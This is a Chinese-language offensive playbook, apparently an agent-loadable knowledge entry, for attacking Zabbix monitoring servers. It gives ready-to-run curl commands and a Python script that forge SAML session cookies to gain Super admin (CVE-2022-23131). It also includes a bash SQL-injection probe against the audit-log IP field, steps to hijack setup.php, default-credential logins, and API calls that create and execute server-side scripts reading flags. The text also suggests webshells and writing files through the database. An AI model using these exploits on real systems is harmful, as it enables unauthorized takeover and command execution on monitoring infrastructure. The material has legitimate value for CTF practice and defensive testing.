---
title: Zabbix 会话伪造与 SQL 注入攻击面
categories: ["web"]
topics: ["Zabbix 会话伪造", "zbx_session 签名缺陷", "审计日志注入", "Zabbix 管理面 RCE"]
signals: ["zbx_session", "saml_data", "apiinfo.version", "zabbix.php", "setup.php"]
load_when: 目标出现 Zabbix 登录页或 /api_jsonrpc.php，需要判断能否伪造会话进后台、或从审计日志注入拿到命令执行时加载。
---

# Zabbix 会话伪造与 SQL 注入攻击面

> **适用版本**：CVE-2022-23131 影响 Zabbix 5.4.x < 5.4.9 与 6.0.x < 6.0.1（SAML 场景）；CVE-2022-23134 影响 5.4.0–5.4.8 一线；CVE-2024-22120 影响 6.0.x / 6.4.x / 7.0.x 的早期补丁级别。
> **最后更新**：2026-12-06
> **覆盖**：zbx_session 结构与伪造、SAML 用户名属性、CVE-2024-22120 审计日志 SQL 注入、CVE-2022-23134 setup 绕过、默认凭据、Scripts/Media type 落地、版本指纹。
> **参考**：Zabbix 官方 ZBX 安全工单、NVD 条目、Zabbix 文档（见文末）。所有版本边界以官方公告为准，本文标注"需实测"处必须现场验证。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：`/api_jsonrpc.php` 存在且 `apiinfo.version` 未认证可调用——这是 Zabbix 最省事的指纹，一次 POST 就能同时确认产品、版本和 API 可用性。页面侧再看 `/index.php` 的 title、`/assets/` 静态路径与 footer 的版本号。

5 分钟命令清单（只读）：

```bash
T=http://10.10.10.10
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64)'

# 1) 未认证版本指纹（最可靠）
curl -s -A "$UA" -H 'Content-Type: application/json-rpc' \
  -d '{"jsonrpc":"2.0","method":"apiinfo.version","params":{},"id":1}' \
  "$T/api_jsonrpc.php"; echo

# 2) 页面与静态资源版本线索
curl -s -A "$UA" "$T/index.php" | grep -Eio 'zabbix[^<"]{0,30}|v[0-9]+\.[0-9]+\.[0-9]+' | head -n 5
curl -s -o /dev/null -w 'jsLoader=%{http_code}\n' "$T/jsLoader.php?ver=6.0.1&lang=en_US&showGuiMessages=1"

# 3) 高危入口存活
for p in /setup.php /index.php /zabbix.php?action=dashboard.view /api_jsonrpc.php /chart2.php /imgstore.php; do
  printf '%-42s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' -A "$UA" "$T$p")"
done

# 4) 默认口令与匿名（注意 5.0+ 首次登录强制改密，会自动跳转）
curl -s -i -A "$UA" -c /tmp/zbx.cookie -d 'name=Admin&password=zabbix&enter=Sign+in' \
  "$T/index.php" | grep -Ei '^(HTTP/|location|set-cookie)' | head

# 5) 默认口令登录后直接问 session 是谁
curl -s -b /tmp/zbx.cookie -H 'Content-Type: application/json-rpc' \
  -d '{"jsonrpc":"2.0","method":"user.get","params":{"output":["userid","username","type"]},"id":1}' \
  "$T/api_jsonrpc.php"; echo
```

| 现象 | 推断 |
| --- | --- |
| `apiinfo.version` 返回 `5.4.8` | 命中 23131/23134 的受影响区间，优先试会话伪造与 setup |
| 返回 `6.0.1` 及以上 | 23131 基本已修，转默认口令 / 22120 / 后台功能面 |
| `jsLoader.php?ver=` 报出主版本 | 前端版本与后端可能不一致，以后端 API 版本为准 |
| `/setup.php` 200 且含 "Setup" 字样 | CVE-2022-23134 疑似可利用 |
| 登录响应 302 到 `index.php?reconnect=1` 或改密页 | 默认口令有效但被强制改密策略挡住 |
| `user.get` 未认证返回 "Session terminated, re-login" | 会话无效或 sign 校验未过 |

## 核心知识点

### 1. zbx_session 的结构与校验逻辑【机理已验证，字段需实测】

前端登录态放在 cookie `zbx_session`（4.x 早期为 `zbx_sessionid`），值是 **base64 编码的 JSON**，典型字段：

```json
{"sessionid":"<32 位十六进制>","serverCheckResult":true,"serverCheckTime":1740000000,"sign":"<hex>"}
```

- `sessionid` 对应数据库 `sessions` 表；`sign` 是前端用服务端密钥（`conf/zabbix.conf.php` 同目录的密钥材料）对会话数据做的完整性签名。
- SAML 登录时，cookie 里额外带 `saml_data`（IdP 返回的属性集合），前端据此查 `users` 表建立登录态。
- 6.0 起 `sign` 校验更严格；5.4.x < 5.4.9 的关键缺陷是：**SAML 分支信任 cookie 里的 `saml_data`，没有验证它确实由 IdP 签发**，且 `sign` 校验可被空值/伪造值绕过 → 直接把手写 JSON 塞进 cookie 即可以任意用户身份登录。

判定思路：登录成功后抓自己的 `zbx_session`，base64 解码看字段，再尝试改 `saml_data.username_attribute` 是否被接受（改错用户名会得到"用户不存在"而不是"签名无效"，这是旁证）。

### 2. SAML 用户名属性 → 后台身份【需实测】

正常流程：用户被重定向到 IdP → 认证后回跳 `/index.php?acs=1` → 前端读取 SAML 断言里的用户名属性（`username_attribute`，或配置的 `User name attribute` 映射）→ 在 `users` 表里查同名账号 → 写 session。

伪造要点：
- `username_attribute` 必须命中**已存在**的用户名，默认安装是 `Admin`（大小写敏感，`admin` 往往不是同一个账号）。
- 5.4/6.0 的 JSON 形态大致为 `{"saml_data":{"username_attribute":"Admin"},"sign":""}`，不同补丁级别字段增删不同，需按目标版本实测；有的 PoC 还要补 `sessionid`、`serverCheckResult`。
- 前端是否接受取决于 SAML 认证是否启用（`[SAML]`/IdP 配置存在）。未启用 SAML 时这条链大概率不成立，改走默认口令或 23134。

登录成功后立刻 `user.get` 验证：返回 `type: 3`（Super admin）/`1`（Admin）即拿到后台。

### 3. CVE-2024-22120：审计日志里的 SQL 注入【需实测】

- 位置：Zabbix Server 写 `auditlog` 表时，`clientip` 字段未参数化（"Audit log" 的 "IP address" 列）。
- 触发：任何会写审计日志的动作（登录、配置变更）都会落一条记录；攻击者控制并污染 `clientip` 值即可把 SQL 片段带进 insert/update 语句。
- 前提两条：① 有能触发审计日志的账号（通常 Admin/Super admin，CTF 里默认口令或伪造会话即可）；② 能控制被记录的来源 IP——直连时是 TCP 源地址，反代场景下是 `X-Forwarded-For` 等头（是否生效取决于 `TRUSTED_PROXIES`/前端配置）。公网直连时更常见的做法是先用 23131 进后台，再用"管理 → 审计日志"的过滤/排序参数二次注入。
- 后果：可读 `users` 表（`passwd`、`salt`）、可 `SELECT ... INTO OUTFILE` 写 PHP 到 Web 根（MySQL 需 `FILE` 权限且 `secure_file_priv` 允许）→ 命令执行；PostgreSQL 可 `COPY ... TO PROGRAM` 直接执行命令（需超级用户）。

判定：把单引号/注释塞进 IP 相关输入后，观察是否出现 SQL 报错或在审计日志里看到被截断的记录。

### 4. CVE-2022-23134：安装完成后 setup.php 未封锁【需实测】

- 现象：安装程序本应在 `conf/zabbix.conf.php` 存在后拒绝访问，但受影响版本对 `setup` 目录的拦截不完整，`/setup.php` 仍可走完向导。
- 危害：向导最后一步会写 `conf/zabbix.conf.php`（数据库地址、账号、密码、`ZBX_SERVER` 等）。把数据库指到自己控制的 MySQL，塞入管理员用户与"脚本/媒体类型"，即可在前端触发命令执行。
- 前提：`conf/` 目录对 Web 用户可写（Docker 镜像、一键包常见），且目标未把 `setup` 目录整段 deny。
- 判定：`curl -s -o /dev/null -w '%{http_code}' "$T/setup.php"` 为 200 且页面是向导第一步（不是跳登录页）。

### 5. 默认凭据与匿名访问面【已验证】

- `Admin/zabbix`：Zabbix 5.0 之前默认；5.0+ 首次登录强制改密，但 CTF 与内网常保留默认。
- `guest`：无密码，只能看部分 dashboard；`/zabbix.php?action=dashboard.view` 匿名可达说明 `[guest]` 开着。
- API 登录：`user.login` 拿到 `auth` 后所有方法可用；6.0+ 可用 API token（`Authorization: Bearer <token>`）。
- 配置里的数据库口令：`/etc/zabbix/zabbix_server.conf` 的 `DBPassword`、前端 `/etc/zabbix/web/zabbix.conf.php` 的 `$DB['PASSWORD']`（通常与 server 同库）。

### 6. 管理面 → 命令执行的三条路【前两条已验证，导出型需实测】

1. **Scripts（推荐）**：`Administration → Scripts` 新建脚本，`Execute on` 选 `Zabbix server`（在前端服务器上跑，身份是 Web/PHP 进程或 zabbix 用户）或选 agent（需 agent `EnableRemoteCommands=1` 且 `AllowKey=system.run[*]`）。之后在 `Monitoring → Hosts` 上点 "Execute script" 就能回显。
2. **Media type + Action**：`Alerts → Media types` 新建 "Script" 类型，脚本路径由 `AlertScriptsPath`（默认 `/usr/lib/zabbix/alertscripts`）决定；再建 Action 触发告警 → 脚本被 server 执行。
3. **Item key `system.run`**：直接给主机加 `system.run["id"]` 类型 item，由 agent 执行；需要 agent 侧放开限制，最容易被拦住。

补充：Zabbix 的 "Webhook" 媒体类型是前端 JS，可打 SSRF（从浏览器或 server 侧取 URL）；dashboard 的 "URL" 控件是 iframe，只影响访问者浏览器。

## 攻击链与解题流程

### Step 1 版本与入口确认

**目的**：用未认证的 `apiinfo.version` 锁定补丁级别，决定走 23131、23134 还是默认口令。
**命令**：

```bash
curl -s -H 'Content-Type: application/json-rpc' \
  -d '{"jsonrpc":"2.0","method":"apiinfo.version","params":{},"id":1}' \
  "http://10.10.10.10/api_jsonrpc.php"
curl -s -o /dev/null -w 'setup=%{http_code}\n' "http://10.10.10.10/setup.php"
```

**前提**：80/8080 可达；API 未做 IP 白名单。
**失败分支**：`apiinfo.version` 被禁用 → 从 `/index.php` footer、`/assets/` 哈希路径、`jsLoader.php?ver=` 推版本；页面 502 → 反向代理超时，直接打 8080/8443。

### Step 2 默认口令与匿名面

**目的**：用最低成本拿一个可用会话，避免直接上前端伪造。
**命令**：

```bash
curl -s -i -c /tmp/zbx.cookie -d 'name=Admin&password=zabbix&enter=Sign+in' \
  "http://10.10.10.10/index.php" | grep -Ei 'HTTP/|location'
curl -s -b /tmp/zbx.cookie -H 'Content-Type: application/json-rpc' \
  -d '{"jsonrpc":"2.0","method":"user.get","params":{"output":["username","type"]},"id":1}' \
  "http://10.10.10.10/api_jsonrpc.php"
```

**前提**：默认账号未被改；无登录失败锁定策略。
**失败分支**：返回 "Login name or password is incorrect" → 换 `guest`（空密码）、试常见弱口令 `Admin/Admin`、`Admin/zabbix123`；被强制改密 → 继续改密页（改完即等于接管），或转 Step 3。

### Step 3 zbx_session 会话伪造（CVE-2022-23131）

**目的**：不碰口令，直接构造 SAML 身份 cookie 拿到 Super admin。
**命令**：

```bash
# 生成候选 cookie（字段按目标版本增删，先用最小形态）
python3 - <<'PY'
import base64, json
p = {"saml_data": {"username_attribute": "Admin"}, "sign": ""}
print(base64.b64encode(json.dumps(p, separators=(',', ':')).encode()).decode())
PY
# 投递并验证
CID=$(python3 -c 'import base64,json;print(base64.b64encode(json.dumps({"saml_data":{"username_attribute":"Admin"},"sign":""}).encode()).decode())')
curl -s -H "Cookie: zbx_session=$CID" -H 'Content-Type: application/json-rpc' \
  -d '{"jsonrpc":"2.0","method":"user.get","params":{"output":["username","type"]},"id":1}' \
  "http://10.10.10.10/api_jsonrpc.php"
```

**前提**：目标启用了 SAML 认证（存在 IdP 配置）；版本落在受影响区间；用户名 `Admin` 存在。
**失败分支**：`Session terminated, re-login` → 说明 `sign` 被真正校验，补全 `sessionid`/`serverCheckResult` 再试；"用户不存在" → 换真实管理员用户名（可从 `user.get` 报错、登录页提示、或 `users` 表注入拿）；完全不通 → 回 Step 2 或 Step 4。

### Step 4 setup.php 重装接管（CVE-2022-23134）

**目的**：利用未封锁的安装向导改数据库指向，直接造一个管理员。
**命令**：

```bash
curl -s -o /tmp/setup.html -w '%{http_code}\n' "http://10.10.10.10/setup.php"
grep -Eio 'step [0-9]|Database host|Zabbix server details' /tmp/setup.html | head
# 跟进向导（POST 字段随向导 step 变化，需按页面表单逐项填）
curl -s -b /tmp/zbx.setup -c /tmp/zbx.setup -d 'type=0&server=127.0.0.1&port=3306&dbname=zabbix&user=zabbix&password=zabbix' \
  "http://10.10.10.10/setup.php"
```

**前提**：`conf/` 可写；向导未被 `Require all denied`。
**失败分支**：向导 403/302 → 拦截已生效；能开向导但写 conf 失败 → 检查 `conf` 目录属主与 SELinux；写入成功但登录不上 → 自己起的 MySQL 里要预置 `users` 与 `sessions` 表结构（用 Zabbix 同版本 schema）。

### Step 5 后台到命令执行并取 flag

**目的**：用 Scripts 在 server 上执行命令，读 flag、读配置、横向。
**命令**：

```bash
# API 建脚本（Execute on = 0 表示 Zabbix server / 1 表示 agent）
curl -s -b /tmp/zbx.cookie -H 'Content-Type: application/json-rpc' -d '{
  "jsonrpc":"2.0","method":"script.create","params":{
    "name":"pwn","command":"id; hostname; cat /flag* 2>/dev/null",
    "execute_on":0,"scope":2,"type":0},"id":1}' \
  "http://10.10.10.10/api_jsonrpc.php"

# 触发（需要 hostid；先 host.get）
curl -s -b /tmp/zbx.cookie -H 'Content-Type: application/json-rpc' -d '{
  "jsonrpc":"2.0","method":"host.get","params":{"output":["hostid","host"]},"id":1}' \
  "http://10.10.10.10/api_jsonrpc.php"
curl -s -b /tmp/zbx.cookie -H 'Content-Type: application/json-rpc' -d '{
  "jsonrpc":"2.0","method":"script.execute","params":{"scriptid":"1","hostid":"10084"},"id":1}' \
  "http://10.10.10.10/api_jsonrpc.php"
```

**前提**：Super admin 会话；`script.execute` 权限未被 RBAC 收紧。
**失败分支**：返回 "No permissions to call" → 该角色无脚本权限，改走 Media type + Action；`execute_on=0` 报错 → server 侧禁用自定义脚本，改 `system.run` 或 SQLi 写文件；命令无回显 → 用 `> /tmp/o 2>&1` 再读，或写 webshell 到 `/usr/share/zabbix/`。

## 常见变体与绕过

- **cookie 名不同**：4.4/5.0 早期用 `zbx_sessionid`，投递时两个名字都发一份，服务端只认其一。
- **`sign` 必须非空**：部分补丁级别要求 `sign` 字段存在（即使值无效），在 JSON 里补 `"sign":"0"` 或 32 字节 hex 再试。
- **用户名不是 Admin**：从 `saml_data` 里换 `username_attribute`，或用 `user.get` 报错信息、登录页错误提示、`grafana` 式默认名（`admin`、`zabbix`）穷举。
- **SAML 未启用**：23131 不成立；改打 23134 重装，或从 MySQL 泄漏（`/etc/zabbix/zabbix.conf.php`）直接改库里的 `users.passwd`。
- **改写数据库密码哈希**：拿到数据库写权限时，直接把 `users.passwd`/`salt` 换成自己算的 PBKDF2-HMAC-SHA256（10000 次），比爆破快。
- **前端被 WAF 挡 `saml_data`**：把 base64 结果做 URL 编码、分号拼接、`Cookie: zbx_session=<a>; other=1` 拆分重发；有的 WAF 只解一层 base64。
- **22120 注入点被参数化**：改从 "Audit log" 的过滤/排序参数、`action=auditlog.list` 的 `filter_set` 提交处找二次注入。
- **脚本执行被禁用**：`Administration → Scripts` 灰掉时仍可用 `host.get` + `item.create`（`system.run`）在 agent 侧落地，前提是 agent 允许。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 / 说明 | 用途 |
| --- | --- | --- |
| curl | >= 7.68 | 端点探测、API 调用、cookie 投递 |
| python3 | >= 3.8（标准库即可） | 生成/解码 zbx_session，批量探针 |
| sqlmap | 最新（`--dbms=mysql`） | 22120 注入点验证与取数 |
| mysql-client | 与目标同大版本 | 读 `users`/`sessions`、`INTO OUTFILE` |
| jq | >= 1.6 | 解析 API 返回 |
| requests | >= 2.25 | 需要保持会话的脚本 |

### 模板 1：zbx_session 生成与验证（多形态穷举）

```python
#!/usr/bin/env python3
"""CVE-2022-23131 只读验证：生成多种 cookie 形态，用 user.get 判定是否被接受。"""
import base64, json, sys, requests
urllib3 = __import__("urllib3"); urllib3.disable_warnings()

T = sys.argv[1].rstrip("/")
USERS = ["Admin", "admin", "Zabbix"]
FORMS = [
    lambda u: {"saml_data": {"username_attribute": u}, "sign": ""},
    lambda u: {"saml_data": {"username_attribute": u}, "sign": "0" * 32},
    lambda u: {"saml_data": {"username_attribute": u}, "sessionid": "0" * 32,
               "serverCheckResult": True, "serverCheckTime": 0, "sign": ""},
]

def b64(o):
    return base64.b64encode(json.dumps(o, separators=(",", ":")).encode()).decode()

for u in USERS:
    for i, f in enumerate(FORMS):
        c = b64(f(u))
        r = requests.post(f"{T}/api_jsonrpc.php",
                          headers={"Content-Type": "application/json-rpc",
                                   "Cookie": f"zbx_session={c}"},
                          json={"jsonrpc": "2.0", "method": "user.get",
                                "params": {"output": ["username", "type"]}, "id": 1},
                          timeout=15, verify=False)
        ok = r.status_code == 200 and '"result"' in r.text
        print(f"user={u:8} form={i} status={r.status_code} ok={ok} body={r.text[:120]}")
```

### 模板 2：22120 注入点探针（审计日志 IP 字段）

```bash
#!/usr/bin/env bash
# usage: ./zbx_audit_sqli.sh http://10.10.10.10 /tmp/zbx.cookie
T="${1:?target}"; C="${2:?cookie file}"
SID=$(grep -i zbx_session "$C" | awk '{print $NF}' | tail -1)

payloads=(
  "127.0.0.1'"
  "127.0.0.1' AND SLEEP(3)-- -"
  "127.0.0.1'||(SELECT 1)-- -"
)
for p in "${payloads[@]}"; do
  start=$(date +%s%3N)
  curl -s -o /dev/null -b "zbx_session=$SID" -H "X-Forwarded-For: $p" \
    "$T/zabbix.php?action=auditlog.list"
  end=$(date +%s%3N)
  printf 'payload=%-32s elapsed=%sms\n' "$p" "$((end-start))"
done
# 有时间差（>3000ms）或日志被截断即疑似注入成功
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| base64 后未处理 `+`/`=` | 服务端拿到空会话或 400 | cookie 值做 URL 编码，或改用 `base64.urlsafe_b64encode` 后适配 |
| 用户名大小写不对 | "用户不存在"/回到登录页 | 用 `Admin`（默认）、从注入的 `users` 表或登录报错确认 |
| 5.0+ 强制改密当成"登录失败" | 302 到 `index.php?reconnect=1` | 跟随后续改密页，改完即接管 |
| 没开 SAML 却死磕 23131 | 始终 "Session terminated" | 看 `user.get` 未认证报错文本，改走 23134/默认口令 |
| `setup.php` 200 就当能利用 | 向导页面 200 但提交被拒 | 检查 `conf/` 是否可写、SELinux、是否 `Require all denied` |
| 22120 打不中 | 无时间差、无报错 | 先确认能控制审计日志里的 clientip（直连 vs 反代信任链） |
| `script.execute` 无权限 | "No permissions to call script.execute" | 换 Super admin 角色，或走媒体类型 + Action |
| 把 dashboard URL 控件当 SSRF | 只影响浏览器，server 无请求 | 用 Webhook 媒体类型或前端脚本测试 server 侧出网 |

## 进阶方向

- **SAML 全链**：`/index.php?acs=1` 的断言语义、`username_attribute` 与 `users` 表映射、IdP 元数据泄漏（`/index.php?action=authentication.edit`）都值得细看。
- **数据库直连**：拿到 `zabbix.conf.php` 后直接 `mysql -h` 读 `users`/`sessions`/`auditlog`，比前端注入更稳。
- **RBAC 绕过**：Zabbix 角色（User role）权限位在前端与 API 两处校验，历史上有过"只在前端隐藏按钮"的差异，值得枚举 API 方法。
- **agent 侧面**：`zabbix_agentd.conf` 的 `AllowKey`、`UserParameter`、主动模式注册，常被忽视但能直接执行命令。
- **图表/地图 SSRF**：`chart2.php`、`imgstore.php` 与 Graph 的 image URL 参数，历史版本出现过参数注入与文件读取。
- **CVE-2024-22120 变体**：从纯 SQL 读取到 `INTO OUTFILE` 写 PHP 需要 MySQL `FILE` 权限，PostgreSQL 部署则可直接 `COPY TO PROGRAM`。
- **检测视角**：审计日志中 `clientip` 含引号、`script.create` 后紧跟 `script.execute`、`setup.php` 被访问，都是高价值告警。

## 参考来源

1. Zabbix 安全工单 — CVE-2022-23131（ZBX-20350） — https://support.zabbix.com/browse/ZBX-20350（访问于 2026-12-06）
2. Zabbix 安全工单 — CVE-2022-23134（ZBX-20384） — https://support.zabbix.com/browse/ZBX-20384（访问于 2026-12-06）
3. Zabbix 安全工单 — CVE-2024-22120（ZBX-25623） — https://support.zabbix.com/browse/ZBX-25623（访问于 2026-12-06）
4. NVD — CVE-2022-23131 — https://nvd.nist.gov/vuln/detail/CVE-2022-23131（访问于 2026-12-06）
5. NVD — CVE-2024-22120 — https://nvd.nist.gov/vuln/detail/CVE-2024-22120（访问于 2026-12-06）
6. Zabbix 文档 — Scripts（管理 → 脚本） — https://www.zabbix.com/documentation/current/en/manual/web_interface/frontend_sections/administration/scripts（访问于 2026-12-06）
7. Zabbix 文档 — API 参考 — https://www.zabbix.com/documentation/current/en/manual/api（访问于 2026-12-06）
8. Zabbix 官方安全公告列表 — https://www.zabbix.com/security_notices（访问于 2026-12-06）
